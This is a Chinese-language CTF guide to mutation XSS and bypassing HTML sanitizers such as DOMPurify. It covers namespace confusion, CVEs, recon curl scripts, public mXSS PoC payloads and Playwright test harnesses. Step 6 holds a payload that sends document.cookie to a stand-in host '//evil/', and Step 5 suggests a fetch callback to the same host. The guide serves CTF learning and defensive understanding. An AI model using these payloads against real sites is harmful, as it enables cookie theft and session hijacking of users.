---
title: CTF Web - mXSS 与 HTML Sanitizer 绕过
categories: ["web"]
topics:
  - mXSS
  - DOMPurify
  - sanitizer 绕过
  - 命名空间混淆
  - parse-serialize 往返
  - Trusted Types
signals:
  - dompurify
  - mxss
  - sanitize
  - innerhtml
  - createcontextualfragment
  - svg mathml
  - noscript
load_when: 前端把用户 HTML 交给 DOMPurify/sanitizer 再插入 DOM、题目给旧版净化库或允许 SVG/MathML 时。
---
# CTF Web — mXSS 与 HTML Sanitizer 绕过

> **适用版本**: DOMPurify 2.0.x–3.1.x, Chrome 130, Firefox 133, Safari 18, HTML Standard 2026 版解析算法
> **最后更新**: 2026-12-04
> **覆盖**: parse/serialize 往返差异, 命名空间混淆, DOMPurify 历史 CVE, template/form/noscript 作用域, mXSS 判定流程
> **参考**: HTML Standard 解析章节, DOMPurify 安全公告, MDN innerHTML, PortSwigger DOM XSS

---

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

mXSS（mutation XSS）不是「过滤没做」，而是「过滤时的树」与「浏览器最终渲染的树」不是同一棵。看到 sanitizer 就不要先找漏掉的标签，先问一句：净化发生在哪个上下文、序列化后又回到哪个上下文。

### 第一信号

- 前端出现 `DOMPurify.sanitize(...)`、`sanitizer.sanitize()`、`xss()`、`filterXSS()`。
- 输入被净化后仍拼进 `innerHTML`、`insertAdjacentHTML`、`document.write`、`createContextualFragment`。
- 允许列表里含 `svg`、`math`、`mtext`、`mglyph`、`style`、`template`、`form`、`noscript` 之一。
- 题目的 DOMPurify 版本低于 2.0.17、2.5.4、3.1.3 这些修复点之一。
- 页面有「预览」「渲染 markdown」「富文本签名」这类先洗后显的功能。

### 5 分钟检查清单

```bash
# 1. 抓净化库版本与调用点
curl -s 'http://t/' | grep -o -E '(dompurify[^"'"'"']*\.js[^"'"'"']*|DOMPurify\.version[^;]*)' | sort -u
curl -s 'http://t/static/app.js' | grep -n -E 'sanitize|innerHTML|insertAdjacentHTML' | head -20

# 2. 确认是纯前端净化还是服务端净化
curl -s -X POST 'http://t/preview' -d 'html=<math><mtext><table><mglyph><style>' | head -c 400

# 3. 看净化后的字节是否与输入等价（等价说明它只做了黑名单删除）
curl -s -X POST 'http://t/preview' --data-urlencode 'html=<img src=x onerror=alert(1)//' | grep -o 'alert(1)' | head -1

# 4. 有 bot 时：确认 bot 用的浏览器版本与是否开 JS（脚本开关决定 noscript 解析路径）
```

### 现象 → 推断

| 现象 | 推断 |
| --- | --- |
| `<img src=x onerror=...>` 被删但 `<svg onload>` 保留 | 允许列表含 SVG，走命名空间混淆 |
| 净化后属性值里多出实体 `&lt;` | serialize 阶段重编码，reparse 可能解码回标签 |
| 同一 payload 本地 Chromium 弹窗、题目 bot 不弹 | 解析器版本/noscript 开关差异，需按 bot 环境实测 |
| `style` 标签内容原样保留 | foreign content 里 `style` 是 raw text，是 mXSS 经典跳板 |
| 净化输出被 `textContent` 赋值 | 不构成 HTML 注入，换 sink 或找二次渲染点 |

---

## 核心知识点

### parse/serialize 往返为何不等价

`innerHTML` 读取是「序列化 DOM」，写入是「片段解析」。规范明确：serialize-parse roundtrip 不保证返回原树（同一结论见 CVE-2020-26870 描述）。三条差异来源：

1. 命名空间：`<svg>`/`<math>` 的子树处于 foreign content，序列化时丢失命名空间前缀信息，重新解析时可能落回 HTML 命名空间。
2. 隐式插入/移动：`<form>` 有「form element pointer」不嵌套；`<table>` 用 foster parenting 把非表格内容提到表前。
3. raw text 元素：`<style>`、`<script>`、`<textarea>`、`<title>` 的内容不按标记解析；`<noscript>` 取决于 scripting flag。

### 命名空间混淆：SVG 与 MathML

HTML 解析器遇到 `<svg>` 或 `<math>` 进入 foreign content，规则与 HTML 分支不同：`<style>` 内容变成文本、`</p>` 不完全按 HTML 闭合规则、`<mtext>`/`<mglyph>` 等是 MathML 特有元素。净化库若按 HTML 语义判断「`<style>` 里全是文本，安全」，一旦序列化后再放回 HTML 上下文，`</style>` 就会被当作真实闭合标签，后面的内容重新变成标记。

经典结构（Cure53 2020 mXSS，公开 PoC 形如）：

```html
<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">
```

`<!--` 让 `-->` 在注释里被吞掉一半，reparse 后注释提前结束，`<img>` 落到可执行位置。

### DOMPurify 历史 CVE 与修复版本

| CVE | 影响版本 | 修复版本 | 机制 |
| --- | --- | --- | --- |
| CVE-2020-26870 | < 2.0.17 | 2.0.17 | MathML 命名空间在 serialize-parse 后从 HTML 变成 MathML，`FORM` 嵌套触发；2.0.17 发布说明为「Fixed another bypass causing mXSS by using MathML」 |
| CVE-2024-45801 | < 2.5.4 与 < 3.1.3 | 2.5.4 / 3.1.3 | 特殊嵌套绕过深度检查，并可用原型污染削弱深度检查；CVSS 7.0，CWE-1321，修复提交 1e52026（3.x）与 26e1d69（2.x） |
| CVE-2024-47875 | 与深度检查相关的另一条 mXSS（版本区间需核对 advisory） | 3.1.7 一线（需实测） | 同上家族：嵌套深度与 `DOMPurify` 内部 `depth` 计数（仅推测，未逐条验证） |

结论：CTF 里给 `DOMPurify 2.0.16`、`3.1.2` 这类版本时，先试公开 PoC，不要自己盲猜结构。当前主线版本（3.2.x）默认不允许 SVG/MathML 的 raw text 逃逸，需实测。

### template、form 与 noscript 的作用域

- `<template>`：内容存放在 `template.content`（DocumentFragment），`innerHTML` 序列化与重新解析的上下文不同，模板内元素在克隆前不参与主文档树，净化器遍历时容易漏掉。
- `<form>`：HTML 解析不允许 form 嵌套，第二个 `<form>` 开始标签被忽略；但 foreign content 中重新进入 HTML 分支时可能被解析成新元素，这正是 CVE-2020-26870 的骨架。
- `<noscript>`：scripting flag 为 enabled 时内容是 raw text；disabled 时内容是正常标记。服务端净化（如 Python bleach、Java jsoup，均按「无脚本」处理）与浏览器（有脚本）看到两棵不同的树，这是 mXSS 的高产路径。
- `<select>`、`<table>` 的隐式闭合也会搬动节点，配合 `<option>`、`<style>` 可制造二次解析差异。

### innerHTML、insertAdjacentHTML 与 createContextualFragment

- `element.innerHTML = s`：以该元素为上下文节点跑 fragment parsing，`<tr>` 在 `<div>` 里会被丢弃，在 `<table>` 里会保留——上下文决定结果。
- `range.createContextualFragment(s)`：以 range 起点父节点为上下文，**不做任何净化**，MDN 明确把它列为 injection sink；启用 Trusted Types 时传字符串会抛 `TypeError`。
- `document.write`：解析器插入模式，会改变整个文档的树构建状态，最容易制造差异。
- 想在本地复现 mXSS，必须用真实浏览器的解析器（Playwright/Puppeteer），`html5lib` 之类的纯 Python 实现与 Chromium 在边角行为上并不完全一致（需实测）。

### Trusted Types 与净化策略

`Content-Security-Policy: require-trusted-types-for 'script'; trusted-types dompurify` 让 `innerHTML` 只接受 `TrustedHTML`。绕过不看 CSP，看**策略函数本身是否等价于 `return input`**：CTF 里常见 `trustedTypes.createPolicy('default', {createHTML: s => s})` 这种「透明策略」，等于没有净化。

---

## 攻击链与解题流程

### Step 1：定位净化链路

前提：能读到前端 JS。失败分支：代码被压缩时按字符串搜 `sanitize`、`createHTML`、`.innerHTML=`。

```bash
curl -s 'http://t/' | grep -o -E 'src="[^"]+\.js[^"]*"' | cut -d'"' -f2 | while read -r j; do
  echo "== $j"; curl -s "http://t$j" | grep -o -E 'DOMPurify[.a-zA-Z]*|createPolicy|innerHTML|insertAdjacentHTML' | sort -u
done
```

### Step 2：确认版本与 sink 上下文

前提：库文件可访问。失败分支：版本号被剥掉时按行为判（`<math><mtext>` 是否原样输出）。

```bash
curl -s 'http://t/js/purify.min.js' | grep -o -E 'version\s*[:=]\s*"[0-9.]+"' | head -3
curl -s 'http://t/' | grep -n 'innerHTML' | head
```

### Step 3：先跑公开 PoC

前提：版本命中 CVE 区间。失败分支：返回 403/被过滤时改属性名或换事件（`onerror`→`onload`、`ontoggle`）。

```bash
p='<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">'
curl -s -X POST 'http://t/preview' --data-urlencode "html=$p" | grep -o 'onerror' | head -1
```

### Step 4：构造双解析探测

前提：需要判断「洗后是否还被二次解析」。失败分支：无法执行 JS 时退回字符串差分。

```bash
python3 - <<'PY'
import requests
u="http://t/preview"; p="<math><mtext><style><img src=x onerror=alert(1)></style></mtext></math>"
r=requests.post(u,data={"html":p},timeout=10)
print("resp len",len(r.text)); print(r.text[:400])
PY
```

### Step 5：浏览器里验证真实解析

前提：本机能跑 headless 浏览器。失败分支：无浏览器时用题目 bot，payload 里加 `fetch('//evil/'+document.domain)` 观察是否回连。

```bash
python3 - <<'PY'
from playwright.sync_api import sync_playwright
p = '<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=window.__x=1>">'
with sync_playwright() as pw:
    b = pw.chromium.launch(); pg = b.new_page()
    pg.set_content("<div id=c></div>")
    pg.evaluate("s => document.getElementById('c').innerHTML = s", p)
    print("executed:", pg.evaluate("() => window.__x"))
    print("tree:", pg.evaluate("() => document.getElementById('c').innerHTML")[:300])
    b.close()
PY
```

### Step 6：打通到 flag

前提：bot 带 cookie 访问。失败分支：cookie 为 HttpOnly 时改读页面内 token 或走 CSRF 改状态。

```html
<img src=x onerror="new Image().src='//evil/?'+encodeURIComponent(document.cookie)">
```

---

## 常见变体与绕过

| 变体 | 要点 |
| --- | --- |
| 注释/实体重编码 | 用 `<!--`、`-->`、`&lt;style&gt;` 制造「洗时是文本、显时是标记」 |
| `<svg><style>` raw text | foreign content 下 style 是文本，逃出后 `</style>` 生效 |
| `<noscript>` 开关差异 | 服务端按无脚本洗，浏览器按有脚本解析 |
| `<template>` 深藏 | 净化遍历不进 `content`，克隆时进入主树 |
| `<form>` 嵌套 | 利用 form pointer 让 reparse 产生新元素（CVE-2020-26870） |
| 深度检查绕过 | 超深嵌套让净化器的 depth 计数提前返回（CVE-2024-45801 家族） |
| 原型污染削弱配置 | `Object.prototype` 上放 `ALLOWED_ATTR` 之类键改变行为（需实测是否被 3.1.3+ 阻断） |
| 自定义元素与 `is=` | `<x-foo is=script>` 之类分发差异，多数现代浏览器已收紧（仅推测） |
| 二次净化差 | 净化后存库、渲染时又拼一次，第二跳才触发 |

---

## 工具与脚本模板

### 批量 PoC 回放

```bash
#!/usr/bin/env bash
# 对一批 mXSS payload 打同一个净化接口，输出保留情况
u="${1:?usage: $0 <url>}"; f="${2:-payloads.txt}"
while IFS= read -r p; do
  [ -z "$p" ] && continue
  out=$(curl -s -X POST "$u" --data-urlencode "html=$p")
  printf '%-6s onerr=%s style=%s math=%s  %s\n' \
    "${#out}" \
    "$(printf '%s' "$out" | grep -c onerror)" \
    "$(printf '%s' "$out" | grep -c '<style')" \
    "$(printf '%s' "$out" | grep -c '<math')" \
    "$(printf '%s' "$p" | head -c 60)"
done < "$f"
```

### Playwright：解析差异与执行判定

```python
from playwright.sync_api import sync_playwright

CASES = [
    '<math><mtext><table><mglyph><style><!--</style><img src=1 onerror=window.__x=1>">',
    '<svg></p><style><a id="</style><img src=1 onerror=window.__x=1>">',
    '<form><math><mtext></form><form><mglyph><style></math><img src=1 onerror=window.__x=1>',
    '<noscript><p title="</noscript><img src=1 onerror=window.__x=1>">',
]

with sync_playwright() as pw:
    b = pw.chromium.launch()
    for p in CASES:
        pg = b.new_page()
        pg.set_content("<div id=c></div>")
        pg.evaluate("s => { document.getElementById('c').innerHTML = s; }", p)
        once = pg.evaluate("() => document.getElementById('c').innerHTML")
        pg.evaluate("s => { document.getElementById('c').innerHTML = s; }", once)  # 二次往返
        twice = pg.evaluate("() => document.getElementById('c').innerHTML")
        print("EXEC:", pg.evaluate("() => window.__x"), "| CHANGED:", once != twice, "|", p[:48])
        pg.close()
    b.close()
```

判据：`once != twice` 即存在往返差异，`EXEC=True` 即构成 mXSS。

---

## 易错点与验证

| 现象 | 原因 | 验证方法 |
| --- | --- | --- |
| 公开 PoC 本地弹、远程不弹 | 浏览器版本或净化版本不同 | 比对 `DOMPurify.version` 与 bot 的 UA |
| 净化输出里 `<img>` 没了 | sanitizer 真的拦了标签，不是 mXSS | 抓净化响应原文，看标签是否存在 |
| 输出里出现 `&lt;img` | 只是编码，不是注入 | 直接把该字符串塞回 `innerHTML` 看是否变元素 |
| `html5lib` 复现失败 | 纯 Python 解析器与浏览器差异 | 换 Playwright 真实浏览器 |
| 用 `textContent` 渲染仍以为能打 | 没有 HTML 解析 | 找真正的 HTML sink |
| form 嵌套 payload 无效果 | 顶层已有 `<form>`，pointer 被占 | 先闭合已有 form 再注入 |
| 深度 payload 超时 | 嵌套过深触发浏览器限制 | 减半层数重试，记录阈值 |
| Trusted Types 下报 TypeError | 传了字符串且无 default policy | 找 `createPolicy('default')` 的透明实现 |

---

## 进阶方向

- 自研 sanitizer 的通病：用正则删标签、只洗一次、按字符串相等判断安全。可以拿 HTML5 解析器差分测试找差异。
- 与 CSP 组合：净化不可靠时看 `script-src` 是否还有 gadget（见 `knowledge/web-csp-bypass-deep.md`）。
- 与 DOM clobbering 组合：`id`/`name` 覆盖全局变量后改变净化配置或判断分支。
- 服务端渲染链：Markdown → HTML → 净化 → 存库 → 二次渲染，每一跳都可能是 mXSS 的入口。
- 关注 DOMPurify 的 `SAFE_FOR_TEMPLATES`、`RETURN_DOM` 等选项，它们改变返回类型，进而改变下游 sink 的行为。

---

## 参考来源

- [HTML Standard — Parsing HTML documents](https://html.spec.whatwg.org/multipage/parsing.html)（访问于 2026-12-04）
- [DOMPurify — GHSA-mmhx-hmjr-r674 (CVE-2024-45801)](https://github.com/cure53/DOMPurify/security/advisories/GHSA-mmhx-hmjr-r674)（访问于 2026-12-04）
- [GitHub Advisory — CVE-2020-26870 dompurify mXSS](https://github.com/advisories/GHSA-63q7-h895-m982)（访问于 2026-12-04）
- [DOMPurify 2.0.17 Release Notes](https://github.com/cure53/DOMPurify/releases/tag/2.0.17)（访问于 2026-12-04）
- [MDN — Range.createContextualFragment()](https://developer.mozilla.org/en-US/docs/Web/API/Range/createContextualFragment)（访问于 2026-12-04）
- [MDN — Element.innerHTML](https://developer.mozilla.org/en-US/docs/Web/API/Element/innerHTML)（访问于 2026-12-04）
- [PortSwigger — DOM-based XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based)（访问于 2026-12-04）
- [OWASP — XSS Filter Evasion Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html)（访问于 2026-12-04）